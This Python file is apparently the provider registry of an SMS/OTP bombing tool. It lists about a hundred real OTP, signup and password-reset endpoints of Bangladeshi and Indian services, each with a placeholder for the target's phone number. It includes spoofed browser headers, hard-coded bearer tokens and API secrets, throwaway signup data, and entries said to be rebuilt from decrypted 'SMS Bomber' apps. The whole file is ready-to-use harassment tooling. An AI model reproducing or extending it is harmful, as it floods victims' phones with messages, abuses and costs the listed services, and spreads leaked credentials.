# -*- coding: utf-8 -*-
"""
Provider registry — ported from the two uploaded files:
  main.py  -> 60 endpoints (BD OTP services)
  bom.py   -> 34 services (BTCL / Bioscope / ePharma / Sailor / Isho / PKLuck ...)

Placeholders used inside url / headers / payload:
  $p0       -> 01887745802
  $c        -> 1887745802      (10 digit, no leading zero)
  $p88      -> 881887745802
  $p880     -> 8801887745802
  $plus88   -> +881887745802
  $plus880  -> +8801887745802
  $intl     -> +88-1887745802
  $rnd6     -> random lowercase letters
  $rnd5     -> random digits
"""

UA1 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36"
UA2 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
UA3 = "Mozilla/5.0 (X11; Linux x66_64; rv:76.0) Gecko/20100101 Firefox/76.0"
UA4 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0"
UA5 = "Mozilla/5.0 (Linux; Android 8.0.0; SM-G960F Build/R16NW) AppleWebKit/537.36"
UA6 = "Mozilla/5.0 (Linux; Android 8.0.0; SM-G960F Build/R16NW) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/62.0.3202.84 Mobile Safari/537.36"
UA7 = "Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 6.0; Trident/4.0)"
UA8 = "Mozilla/5.0 (iPhone; CPU iPhone OS 12_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0 Mobile/15E148 Safari/604.1"
UA9 = "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36"

SC1 = '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
SC2 = '"Not A(Brand";v="8", "Chromium";v="132", "Google Chrome";v="132"'

ROBI_T = ("eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTczNzExNzc2MSwibmJmIjoxNzM3MTE3NzYxLCJleHAiOjE3MzcxMjEzNjEsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.ZIMcWOnJi-7BcYkghuWGOuvK9oJZ9M-aS1G-wasT9OI")

def jh(**extra):
    """json headers"""
    base = {"accept": "application/json, text/plain, */*",
            "content-type": "application/json",
            "accept-language": "en-US,en;q=0.9",
            "user-agent": UA1}
    base.update(extra)
    return dict((k.lower(), v) for k, v in base.items())

def fh(**extra):
    """form headers"""
    base = {"accept": "application/json, text/plain, */*",
            "content-type": "application/x-www-form-urlencoded",
            "user-agent": UA1}
    base.update(extra)
    return dict((k.lower(), v) for k, v in base.items())


PROVIDERS = []

def P(name, method, url, headers=None, body=None, kind="json", params=None, src="main.py", tags=""):
    PROVIDERS.append({
        "id": "p%02d" % (len(PROVIDERS) + 1),
        "name": name,
        "m": method,
        "url": url,
        "h": headers or {},
        "b": body,
        "kind": kind,          # json | data | form | none
        "params": params or {},
        "src": src,
        "tags": tags,
    })


# ============================ main.py : 60 APIs ============================

P("Paperfly", "POST", "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php",
  jh(origin="https://go.paperfly.com.bd", referer="https://go.paperfly.com.bd/"),
  {"full_name": "Johny Singh", "company_name": "lmnxlija",
   "email_address": "lmnxlija9689@gmail.com", "phone_number": "$p0"})

P("Ghoori Learning", "POST", "https://api.ghoorilearning.com/api/auth/signup/otp",
  jh(origin="https://ghoorilearning.com", referer="https://ghoorilearning.com/"),
  {"mobile_no": "$p0"}, params={"_app_platform": "web"})

P("Doctime", "POST", "https://us-central1-doctime-465c7.cloudfunctions.net/sendAuthenticationOTPToPhoneNumber",
  jh(origin="https://doctime.com.bd", referer="https://doctime.com.bd/"),
  {"data": {"country_calling_code": "88", "contact_no": "$p0", "headers": {"PlatForm": "Web"}}})

P("Sundarban Courier", "POST", "https://api-gateway.sundarbancourierltd.com/graphql",
  jh(origin="https://customer.sundarbancourierltd.com", referer="https://customer.sundarbancourierltd.com/"),
  {"operationName": "CreateAccessToken",
   "variables": {"accessTokenFilter": {"userName": "$p0"}},
   "query": "mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) { createAccessToken(accessTokenFilter: $accessTokenFilter) { message statusCode result { phone otpCounter __typename } __typename } }"})

P("Apex4U", "POST", "https://api.apex4u.com/api/auth/login",
  jh(origin="https://apex4u.com", referer="https://apex4u.com/"),
  {"phoneNumber": "$p0"})

P("Robi SendOTP", "POST", "https://webapi.robi.com.bd/v1/send-otp",
  jh(authorization="Bearer " + ROBI_T),
  {"phone_number": "$p0", "type": "doorstep"})

P("Banglalink Validate", "GET", "https://web-api.banglalink.net/api/v1/user/number/validation/$p0",
  jh(origin="https://banglalink.net", referer="https://banglalink.net/"), None, "none")

P("Banglalink OTP", "POST", "https://web-api.banglalink.net/api/v1/user/otp-login/request",
  jh(origin="https://banglalink.net", referer="https://banglalink.net/",
     **{"client-security-token": "1737117495202678a4f37314e5=NDM4MDljM2MxNmQxMWNjNTcwM2JkODAwMjBhMjJkZjY5NDgxODkxMzk3N2MxYWRjZWRjMTc0YWQxODllMWUwZQ"}),
  {"mobile": "$p0"})

P("Grameenphone Web", "POST", "https://webloginda.grameenphone.com/backend/api/v1/otp",
  fh(origin="https://www.grameenphone.com", referer="https://www.grameenphone.com/"),
  {"msisdn": "$p0"}, "data")

P("Robi MyOffer", "POST", "https://webapi.robi.com.bd/v1/send-otp",
  jh(authorization="Bearer " + ROBI_T, **{"x-csrf-token": ROBI_T,
     "origin": "https://www.robi.com.bd", "referer": "https://www.robi.com.bd/"}),
  {"phone_number": "$p0", "type": "my_offer"})

P("Robi DA API", "POST", "https://da-api.robi.com.bd/da-nll/otp/send",
  jh(), {"msisdn": "$p0"})

P("Robi Video Chat", "POST", "https://webapi.robi.com.bd/v1/chat/send-otp",
  jh(authorization="Bearer " + ROBI_T, **{"x-csrf-token": ROBI_T,
     "origin": "https://www.robi.com.bd", "referer": "https://www.robi.com.bd/"}),
  {"phone_number": "$p0", "name": "Johny Singh", "type": "video-chat"})

P("RedX Merchant", "POST", "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp",
  jh(origin="https://redx.com.bd", referer="https://redx.com.bd/"),
  {"phoneNumber": "$p0"})

P("Fundesh", "POST", "https://fundesh.com.bd/api/auth/generateOTP",
  jh(origin="https://fundesh.com.bd", referer="https://fundesh.com.bd/fundesh/profile"),
  {"msisdn": "$p0"}, params={"service_key": ""})

P("Bikroy", "GET", "https://bikroy.com/data/phone_number_login/verifications/phone_login",
  jh(origin="https://bikroy.com", referer="https://bikroy.com/?login-modal=true&redirect-url=/"),
  None, "none", params={"phone": "$p0"})

P("MotionView", "POST", "https://api.motionview.com.bd/api/send-otp-phone-signup",
  jh(origin="https://motionview.com.bd", referer="https://motionview.com.bd/"),
  {"phone": "$p0"})

P("Chorki", "POST", "https://api-dynamic.chorki.com/v2/auth/login",
  jh(origin="https://www.chorki.com", referer="https://www.chorki.com/"),
  {"number": "$plus880"}, params={"country": "BD", "platform": "web", "language": "en"})

P("Jatri / JSL", "POST", "https://user-api.jslglobal.co:444/v2/send-otp",
  jh(origin="https://rental.jatri.co", referer="https://rental.jatri.co/"),
  {"phone": "$plus880", "jatri_token": "J9vuqzxHyaWa3VaT66NsvmQdmUmwwrHj"})

P("ChinaOnlineBD", "GET", "https://chinaonlinebd.com/api/login/getOtp",
  jh(origin="https://chinaonlinebd.com", referer="https://chinaonlinebd.com/login?next=/dashboard",
     token="45601f3d391886fcec5f5a3f26780f21"),
  None, "none", params={"phone": "$p0"})

P("DeeptoPlay", "POST", "https://api.deeptoplay.com/v2/auth/login",
  jh(origin="https://www.deeptoplay.com", referer="https://www.deeptoplay.com/"),
  {"number": "$plus880"}, params={"country": "BD", "platform": "web", "language": "en"})

P("Shikho", "POST", "https://api.shikho.com/auth/v2/send/sms",
  jh(origin="https://shikho.com", referer="https://shikho.com/"),
  {"phone": "$p0", "type": "student", "auth_type": "signup", "vendor": "shikho"})

P("RedX Signup", "POST", "https://api.redx.com.bd/v1/user/signup",
  jh(origin="https://redx.com.bd", referer="https://redx.com.bd/registration/",
     **{"x-access-token": "Bearer null"}),
  {"name": "961096106", "phoneNumber": "$p0", "service": "redx"})

P("Bikroy (raw)", "GET", "https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=$p0",
  {"user-agent": UA9, "accept": "application/json, text/plain, */*"}, None, "none")

P("Bioscope Live", "POST", "https://www.bioscopelive.com/en/login/send-otp?phone=88$p0&operator=bd-otp",
  {"user-agent": UA9}, None, "none")

P("Binge Buzz", "POST", "https://ss.binge.buzz/otp/send/login$p0",
  {"user-agent": UA9}, None, "none")

P("Fundesh (raw)", "POST", "https://fundesh.com.bd/api/auth/generateOTP?service_key=",
  {"content-type": "application/json", "user-agent": UA9},
  {"msisdn": "$p0"}, "data")

P("AppLink", "POST", "https://applink.com.bd/appstore-v4-server/login/otp/request",
  jh(origin="https://applink.com.bd", referer="https://applink.com.bd/"),
  {"msisdn": "88$p0"}, "data")

P("Chokrojan", "POST", "https://chokrojan.com/api/v1/passenger/login/mobile",
  jh(**{"domain-name": "chokrojan.com", "user-platform": "3", "company-id": "1",
        "origin": "https://chokrojan.com", "referer": "https://chokrojan.com/login"}),
  {"mobile_number": "$p0"}, "data")

P("Dhaka Bank EzyBank", "POST", "https://ezybank.dhakabank.com.bd/VerifIDExt2/api/CustOnBoarding/VerifyMobileNumber",
  {"content-type": "application/json", "user-agent": UA4},
  {"AccessToken": "", "TrackingNo": "", "mobileNo": "$p0", "otpSms": "",
   "product_id": "250", "requestChannel": "MOB", "trackingStatus": 5}, "data")

P("Doctime (flag)", "POST", "https://us-central1-doctime-465c7.cloudfunctions.net/sendAuthenticationOTPToPhoneNumber",
  {"content-type": "application/json", "origin": "https://doctime.com.bd",
   "referer": "https://doctime.com.bd/", "user-agent": UA4},
  {"data": {"flag": "https://doctime-core-ap-southeast-1.s3.ap-southeast-1.amazonaws.com/images/country-flags/flag-800.png",
            "code": "88", "contact_no": "$p0", "country_calling_code": "88",
            "headers": {"PlatForm": "Web"}}}, "data")

P("Easy.com.bd", "POST", "https://core.easy.com.bd/api/v1/registration",
  {"content-type": "application/json", "referer": "https://easy.com.bd/", "user-agent": UA4},
  {"name": "Limon Islam", "email": "uyrlhkgxqw@emergentvillage.org", "mobile": "$p0",
   "password": "boss#2022", "password_confirmation": "boss#2022",
   "device_key": "9a28ae67c5704e1fcb50a8fc4ghjea4d"}, "data")

P("Banglalink eShop", "POST", "https://eshop-api.banglalink.net/api/v1/customer/send-otp",
  {"content-type": "application/json", "user-agent": UA4},
  {"type": "phone", "phone": "$p0"}, "data")

P("FSIBL Freedom", "POST", "https://freedom.fsiblbd.com/verifidext/api/CustOnBoarding/VerifyMobileNumber",
  {"content-type": "application/json", "user-agent": UA4},
  {"AccessToken": "", "TrackingNo": "", "mobileNo": "$p0", "otpSms": "",
   "product_id": "122", "requestChannel": "MOB", "trackingStatus": 5})

P("MyGP Cinematic", "POST", "https://api.mygp.cinematic.mobi/api/v1/otp/88$p0/SBENT_3GB7D",
  {"content-type": "application/json", "user-agent": UA4},
  {"accessinfo": {"access_token": "K165S6V6q4C6G7H0y9C4f5W7t5YeC6",
                  "referenceCode": "20190827042622"}})

P("GP FWA (weblogin)", "POST", "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp",
  {"content-type": "application/json", "user-agent": UA5},
  {"phone": "$p0", "email": "", "language": "en"})

P("Hishabee", "POST", "https://app.hishabee.business/api/V2/otp/send?mobile_number=$p0",
  {"content-type": "application/json", "content-length": "0", "user-agent": UA4}, None, "none")

P("Iqra Live", "GET", "http://apibeta.iqra-live.com/api/v1/sent-otp/$p0",
  {"user-agent": UA4}, None, "none")

P("Robi SIVR", "POST", "https://smart1216.robi.com.bd/robi_sivr/public/login/phone",
  {"content-type": "application/json", "user-agent": UA4}, {"cli": "$c"})

P("Jatri v1", "POST", "https://user-api.jslglobal.co:444/v1/send-otp",
  {"origin": "https://rental.jatri.co", "referer": "https://rental.jatri.co/", "user-agent": UA4},
  {"phone": "$plus880", "jatri_token": "J9vuqzxHyaWa3VaT66NsvmQdmUmwwrHj"}, "data")

P("MCB Affiliate", "POST", "https://www.mcbaffiliate.com/Affiliate/RequestOTP",
  fh(**{"user-agent": UA7}), {"PhoneNumber": "$p0"}, "data")

P("Mithai BD", "POST", "https://mithaibd.com/api/login/?lang_code=en&currency_code=BDT",
  {"user-agent": "okhttp/4.2.2", "content-type": "application/json",
   "authorization": "Bearer bWlzNTdAcHJhbmdyb3VwLmNvbTpJWE94N1NVUFYwYUE0Rjg4Nmg4bno5V2I2STUzNTNBQQ=="},
  {"company_id": "2", "password2": "Rahu333@@", "currency_code": "BDT", "user_type": "C",
   "email": "fuckyoubro$p0@gmail.com", "g_id": "", "lang_code": "en",
   "operating_system": "Android", "otp_verify": False, "password1": "Rahu333@@",
   "phone": "$p0", "storefront_id": "5"}, "data")

P("English Moja", "POST", "https://api.englishmojabd.com/api/v1/auth/login",
  {"content-type": "application/json", "user-agent": UA4}, {"phone": "$plus880"}, "data")

P("MoveOn", "POST", "https://moveon.com.bd/api/v1/customer/auth/phone/request-otp",
  jh(origin="https://moveon.com.bd", referer="https://moveon.com.bd/auth/register"),
  {"phone": "$p0"}, "data")

P("Osudpotro", "POST", "https://api.osudpotro.com/api/v1/users/send_otp",
  {"content-type": "application/json", "user-agent": UA4},
  {"mobile": "$intl", "deviceToken": "app", "language": "bn", "os": "android"}, "data")

P("MyGP OTP Login", "GET", "https://mygp.grameenphone.com/mygpapi/v2/otp-login?msisdn=88$p0&lang=en&ng=0",
  {"user-agent": UA6}, None, "none")

P("Paperfly (2)", "POST", "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php",
  {"content-type": "application/json", "user-agent": UA4},
  {"full_name": "Hangama", "company_name": "Hangama",
   "email_address": "hangama@gmail.com", "phone_number": "$p0"}, "data")

P("Qcoom", "POST", "https://auth.qcoom.com/api/v1/otp/send",
  jh(referer="https://qcoom.com/"), {"mobileNumber": "$plus880"})

P("Circle Reseller", "POST", "https://reseller.circle.com.bd/api/v2/auth/signup",
  {"content-type": "application/json", "user-agent": UA7},
  {"name": "$plus880", "email_or_phone": "$plus880", "password": "123456lmn",
   "password_confirmation": "123456lmn", "register_by": "phone"})

P("Shomvob", "POST", "https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=0",
  jh(authorization="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IlNob212b2JUZWNoQVBJVXNlciIsImlhdCI6MTY2MzMzMDkzMn0.4Wa_u0ZL_6I37dYpwVfiJUkjM97V3_INKVzGYlZds1s"),
  {"phone": "$p0"})

P("Sundarban (2)", "POST", "https://api-gateway.sundarbancourierltd.com/graphql",
  {"content-type": "application/json", "user-agent": UA4,
   "referer": "https://customer.sundarbancourierltd.com/",
   "origin": "https://customer.sundarbancourierltd.com"},
  {"operationName": "CreateAccessToken",
   "variables": {"accessTokenFilter": {"userName": "$p0"}},
   "query": "mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) { createAccessToken(accessTokenFilter: $accessTokenFilter) { message statusCode result { phone otpCounter __typename } __typename } }"})

P("Toybox Live", "POST", "https://api.toybox.live/bdapps_handler.php",
  {"content-type": "application/json", "user-agent": UA8},
  {"Operation": "CreateSubscription", "MobileNumber": "88$p0",
   "PackageID": 100, "Secret": "HJKX71%UHYH"}, "data")

P("Win2Gain", "GET", "https://api.win2gain.com/api/Users/RequestOtp?msisdn=88$p0",
  {"sourceplatform": "web", "client": "2", "user-agent": UA4}, None, "none")

P("BD Kepler", "POST", "https://api.bdkepler.com/api_middleware-0.0.1-RELEASE/registration-generate-otp",
  {"content-type": "application/json", "user-agent": UA4},
  {"deviceId": "7dtdhid45c0f0901",
   "deviceInfo": {"deviceInfoSignature": "D0923F3GDHJXJDTIHFDTIGGHURHFATI7605A3FA",
                  "deviceId": "7d8b0agi0g0f0901", "firebaseDeviceToken": "",
                  "manufacturer": "MI", "modelName": "NOTE 10", "osFirmWireBuild": "",
                  "osName": "Android", "osVersion": "10", "rootDevice": 0},
   "operator": "Gp", "walletNumber": "$p0"})

P("Roots Edu Register", "POST", "https://rootsedulive.com/api/auth/register",
  fh(), {"name": "Pagli Khatun", "phone": "88$p0",
         "email": "subap$p0agli2023@gmail.com", "password": "iDSnWh6rzp9KNAY",
         "confirmPassword": "iDSnWh6rzp9KNAY"}, "data")

P("Roots Edu Forgot", "POST", "https://rootsedulive.com/api/auth/forget-password",
  fh(), {"phoneOrEmail": "88$p0"}, "data")

P("MCB Affiliate (2)", "POST", "https://www.mcbaffiliate.com/Affiliate/RequestOTP",
  fh(**{"user-agent": UA7}), {"PhoneNumber": "$p0"}, "data")

P("Hishabee (2)", "POST", "https://app.hishabee.business/api/V2/otp/send?mobile_number=$p0",
  {"content-type": "application/json", "user-agent": UA4}, None, "none")

P("GP FWA (2)", "POST", "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp",
  {"content-type": "application/json", "user-agent": UA5},
  {"phone": "$p0", "email": "", "language": "en"})

P("MyGP Common OTP", "POST", "https://api.mygp.cinematic.mobi/api/v1/send-common-otp/88$p0/",
  {"content-type": "application/json", "user-agent": UA4}, None, "none")


# ============================ bom.py : 34 services ============================

P("BTCL MyBTCL", "POST", "https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json",
  {"content-type": "application/json", "accept": "application/json",
   "origin": "https://mybtcl.btcl.gov.bd", "referer": "https://mybtcl.btcl.gov.bd/register",
   "user-agent": UA9},
  {"phoneNbr": "$p880", "email": "", "OTPType": 1, "userName": ""}, src="bom.py", tags="btcl")

P("BTCL PhoneBill", "POST", "https://phonebill.btcl.com.bd/api/bcare/anonym/sendOTP.json",
  {"content-type": "application/json", "accept": "application/json",
   "origin": "https://phonebill.btcl.com.bd", "referer": "https://phonebill.btcl.com.bd/registerBcare",
   "user-agent": UA9},
  {"phoneNbr": "$p880", "email": "", "OTPType": 1, "userName": ""}, src="bom.py", tags="btcl")

P("BTCL BDIA", "POST", "https://bdia.btcl.com.bd/client/client/registrationMobVerification-2.jsp?moduleID=1",
  {"content-type": "application/x-www-form-urlencoded", "origin": "https://bdia.btcl.com.bd",
   "referer": "https://bdia.btcl.com.bd/client/client/registrationMobVerification-1.jsp?moduleID=1",
   "user-agent": UA9},
  {"actionType": "otpSend", "mobileNo": "$p0"}, "data", src="bom.py", tags="btcl")

P("Bioscope Plus", "POST", "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en",
  {"content-type": "application/json", "accept": "application/json",
   "origin": "https://www.bioscopeplus.com", "referer": "https://www.bioscopeplus.com/",
   "user-agent": UA9},
  {"number": "88$c"}, src="bom.py")

P("BD Tickets", "POST", "https://api.bdtickets.com:20100/v1/auth",
  {"content-type": "application/json", "origin": "https://bdtickets.com",
   "referer": "https://bdtickets.com/", "user-agent": UA9},
  {"createUserCheck": True, "phoneNumber": "$plus88", "applicationChannel": "WEB_APP"}, src="bom.py")

P("Swap BD", "POST", "https://api.swap.com.bd/api/v1/send-otp/v2",
  {"content-type": "application/json", "origin": "https://swap.com.bd",
   "referer": "https://swap.com.bd/", "user-agent": UA9,
   "signature": "JfhpbCI2A9NZt+WAfURnnns/34QgV05RT9vmQkUAcN0="},
  {"phone": "$p0"}, src="bom.py")

P("ILYN Global", "POST", "https://api.ilyn.global/auth/signup",
  {"accept": "application/json, text/plain, */*", "appcode": "ilyn-bd",
   "origin": "https://ilyn.global", "referer": "https://ilyn.global/", "user-agent": UA9},
  {"mobile": "$c", "name": "Rahim", "password": "Xyz12345@"}, "data", src="bom.py")

P("Arogga", "POST", "https://api.arogga.com/auth/v1/sms/send/?f=web&b=Chrome&v=141.0.0.0&os=Windows&osv=10",
  {"accept": "*/*", "content-type": "application/x-www-form-urlencoded",
   "origin": "https://www.arogga.com", "referer": "https://www.arogga.com/", "user-agent": UA9},
  {"mobile": "$p0", "fcmToken": "", "referral": ""}, "data", src="bom.py")

P("Garibook", "POST", "https://api.garibookadmin.com/api/v3/user/login",
  {"content-type": "application/json", "origin": "https://garibook.com",
   "referer": "https://garibook.com/", "user-agent": UA9},
  {"mobile": "$p0", "recaptcha_token": "garibookcaptcha", "channel": "web"}, src="bom.py")

P("Sheba XYZ", "POST", "https://accountkit.sheba.xyz/api/shoot-otp",
  {"content-type": "application/json;charset=UTF-8", "origin": "https://www.sheba.xyz",
   "referer": "https://www.sheba.xyz/", "user-agent": UA9,
   "custom-headers": '{"portal-name": "Customer Web"}'},
  {"mobile": "$plus880", "app_id": "8329815A6D1AE6DD",
   "api_token": "zYGYWdR5BjNrdNJm9M1xto3MjbVyl8QVoJviGrubR90Bn4L7TnvJPScfzxnH"}, src="bom.py")

P("AppLink (apps.)", "POST", "https://apps.applink.com.bd/appstore-v4-server/login/otp/request",
  {"content-type": "application/json", "origin": "https://applink.com.bd",
   "referer": "https://applink.com.bd/", "user-agent": UA9},
  {"msisdn": "880$c"}, src="bom.py")

P("Cinematic WAP", "POST", "https://api.mygp.cinematic.mobi/api/v1/send-common-otp/wap/$plus880",
  {"content-type": "application/json;charset=UTF-8", "origin": "https://cinematic.mobi",
   "referer": "https://cinematic.mobi/", "user-agent": UA9},
  {"headers": {"Content-Type": "application/json", "Access-Control-Allow-Origin": "*",
               "Authorization": "Bearer 1pake4mh5ln64h5t26kpvm3iri"}}, src="bom.py")

P("GP Web OTP", "POST", "https://webloginda.grameenphone.com/backend/api/v1/otp",
  {"content-type": "application/x-www-form-urlencoded", "origin": "https://www.grameenphone.com",
   "referer": "https://www.grameenphone.com/", "user-agent": UA9},
  {"msisdn": "$p0"}, "data", src="bom.py")

P("Sailor Clothing", "POST", "https://backend.sailor.clothing/api/v2/auth/password/forget_request",
  {"content-type": "application/json", "origin": "https://sailor.clothing",
   "referer": "https://sailor.clothing/", "user-agent": UA9,
   "authorization": "Bearer 5637987|3QACHH6dNkj2VMvQ6iJIPm5Ww8ML3pENjBgoChTr"},
  {"email_or_phone": "$p0", "send_code_by": "phone"}, src="bom.py")

P("MedEasy", "GET", "https://api.medeasy.health/api/send-otp/$plus880/",
  {"accept": "application/json", "origin": "https://medeasy.health",
   "referer": "https://medeasy.health/", "user-agent": UA9}, None, "none", src="bom.py")

P("TheClinicall", "POST", "https://theclinicall.com/bkapi/auth/user/otp/signin",
  {"content-type": "application/json", "origin": "https://www.theclinicall.com",
   "referer": "https://www.theclinicall.com/", "user-agent": UA9,
   "authorization": "Bearer Hello"},
  {"countryCode": "BD", "dialCode": "880", "phone": "$c"}, src="bom.py")

P("Care Box", "POST", "https://www.api-care-box.click/api/user/register/?version=otp",
  {"content-type": "application/json", "origin": "https://www.care-box.com",
   "referer": "https://www.care-box.com/", "user-agent": UA9},
  {"Name": "Rahim", "Phone": "$plus880"}, src="bom.py")

P("Renix Care", "POST", "https://renixapi.renixcare.com/sms-api/send-otp",
  {"content-type": "application/json", "origin": "https://renixcare.com",
   "referer": "https://renixcare.com/", "user-agent": UA9},
  {"phone": "$p0"}, src="bom.py")

P("Jayabaji", "POST", "https://www.jayabaji3.com/api/register/check-username",
  {"content-type": "application/json", "device": "desktop", "domain": "www.jayabaji3.com",
   "lang": "bn-bd", "origin": "https://www.jayabaji3.com",
   "referer": "https://www.jayabaji3.com/bn-bd?signup=1", "user-agent": UA9},
  {"username": "sojib$rnd5", "email": "", "mobileno": "$c", "language": "bn",
   "langCountry": "bn-bd"}, src="bom.py")

P("PKLuck Register", "POST", "https://www.pkluck2.com/wps/verification/sms/register",
  {"content-type": "application/json", "device": "web", "language": "BN",
   "merchant": "pklubdtf4", "origin": "https://www.pkluck2.com",
   "referer": "https://www.pkluck2.com/", "user-agent": UA9},
  {"countryDialingCode": "880", "mobileNo": "$p0"}, src="bom.py")

P("PKLuck NoLogin", "POST", "https://www.pkluck2.com/wps/verification/sms/noLogin",
  {"content-type": "application/json", "device": "web", "language": "BN",
   "merchant": "pklubdtf4", "origin": "https://www.pkluck2.com",
   "referer": "https://www.pkluck2.com/", "user-agent": UA9},
  {"mobileNum": "$p0", "countryDialingCode": "880"}, src="bom.py")

P("GP Flexiplan", "POST", "https://gpwebms.grameenphone.com/api/v1/flexiplan-purchase/activation",
  {"content-type": "application/json", "origin": "https://www.grameenphone.com",
   "referer": "https://www.grameenphone.com/", "user-agent": UA9,
   "authorization": "Bearer null"},
  {"payment_mode": "mobile_balance", "longevity": 1, "voice": 100, "data": 0, "fourg": 0,
   "bioscope": 0, "sms": 0, "mca": 0, "price": 69, "msisdn": "$p0",
   "bundle_id": 60817, "is_login": False}, src="bom.py")

P("GP FI FWA", "POST", "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp",
  {"content-type": "application/json", "origin": "https://gpfi.grameenphone.com",
   "referer": "https://gpfi.grameenphone.com/", "user-agent": UA9},
  {"phone": "$p0", "email": "", "language": "en"}, src="bom.py")

P("Mevrik", "POST", "https://channels.mevrik.com:4202/api/v1/claim-session",
  {"content-type": "text/plain", "origin": "https://chat.mevrik.com:4213",
   "referer": "https://chat.mevrik.com:4213/", "user-agent": UA9,
   "x-mevrik-token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOm51bGwsImNoYW5uZWwiOiJncC13ZWJzaXRlIiwibXNpc2RuIjoiOTcxOEE3NTctNjUwOC00NUM0LThEQ0EtQTgxRDhGQUYyMkI2IiwiZGV2aWNlX2lkIjoiZ2VuZXJpYyIsImlhdCI6MTc1OTg2NTMwMSwiaXNzIjoibWV2cmlrLmNvbSIsImV4cCI6MTc1OTg2NzEwMX0.O6gms45yShqhy3tj7Z97vCrgXY5h1EWcPbIGpaJBlmE"},
  {"data": {"user_ref": "$p0", "name": "Rahim"}}, src="bom.py")

P("Priyo Shikkhaloy", "POST", "https://app.priyoshikkhaloy.com/api/user/register-login.php",
  {"user-agent": "okhttp/4.11.0", "content-type": "application/x-www-form-urlencoded"},
  {"mobile": "$p0"}, "data", src="bom.py")

P("Shombhob", "POST", "https://shombhob.com/api/otp-login",
  {"content-type": "application/json", "origin": "https://shombhob.com",
   "referer": "https://shombhob.com/userlogin", "user-agent": UA9,
   "x-requested-with": "XMLHttpRequest"},
  {"phone": "$p0"}, src="bom.py")

P("ePharma", "POST", "https://epharma.com.bd/authentication/send-otp",
  {"content-type": "application/x-www-form-urlencoded; charset=UTF-8",
   "origin": "https://epharma.com.bd", "referer": "https://epharma.com.bd/",
   "x-requested-with": "XMLHttpRequest", "user-agent": UA9},
  {"number": "$plus880"}, "data", src="bom.py")

P("Isho", "POST", "https://www.isho.com/register_otp",
  {"content-type": "application/x-www-form-urlencoded", "origin": "https://www.isho.com",
   "referer": "https://www.isho.com/register", "user-agent": UA9},
  {"phone": "$p0", "email": "$rnd6@gmail.com"}, "data", src="bom.py")


# ==================== SWB Android projects (decrypted) ====================
# Pulled from the 7 Sketchware .swb projects: Custom SMS (BD King), RED-X VIP BOMBER,
# SMS BOM, plus 4 builds of SMS Bomber.  Each project was AES-decrypted, then every
# request block (method + URL + JSON body) was rebuilt as a provider below.

P('Custom SMS (BD King)', 'GET', 'http://device-001-site1.atempurl.com/Custom-sms/halfcustom.php?number=$p0&msg=Hello',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="BD")

P('Ustraa', 'GET', 'https://backend.ustraa.com/rest/V1/api/sendvoiceotp?receiverPhoneNumber=$c',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="IN")

P('Nearbuy', 'GET', 'https://www.nearbuy.com/mobile/api/user/otp/resend/$c',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="IN")

P('Bajaj Finserv', 'GET', 'https://www.bajajfinserv.in/MyAccountLogin/Login/GetOTP$c',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="IN")

P('MagicBricks', 'GET', 'https://accounts.magicbricks.com/userauth/api/resend-otp$c',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="IN")

P('MagicBricks', 'GET', 'https://accounts.magicbricks.com/userauth/login$c',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="IN")

P('McDelivery', 'GET', 'https://be.mcdelivery.co.in/auth/otp/$c',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="IN")

P('TLLMS', 'POST', 'https://identity.tllms.com/api/request_otp',
  jh(), {'feature': '', 'phone': '+91$c', 'type': 'sms', 'app_client_id': 'null'},
  src="swb", tags="IN")

P('Country Delight', 'POST', 'https://api.countrydelight.in/api/auth/new_request_otp',
  jh(), {'new_user': True, 'mobile_no': '$c'},
  src="swb", tags="IN")

P('Samsung India', 'POST', 'https://www.samsung.com/in/api/v1/sso/otp/init',
  jh(), {'user_id': '$c'},
  src="swb", tags="IN")

P('Gromo', 'POST', 'https://api.gromoinsure.com/v1/auth/sendOTP',
  jh(), {'phone': '$c'},
  src="swb", tags="IN")

P('More Retail', 'POST', 'https://omni-api.moreretail.in/api/v1/login/',
  jh(), {'phone_number': '$c', 'hash_key': 'XfsoCeXADQA'},
  src="swb", tags="IN")

P('Trinkerr', 'POST', 'https://prod-backend.trinkerr.com/api/v1/web/traders/generateOtpForLogin',
  jh(), {'mobile': '$c', 'otpOperationType': 'SignUp'},
  src="swb", tags="IN")

P('Khatabook', 'POST', 'https://api.khatabook.com/v1/auth/request-otp',
  jh(), {'country_code': '+91', 'phone': '$c', 'app_signature': 'Jc/Zu7qNqQ2'},
  src="swb", tags="IN")

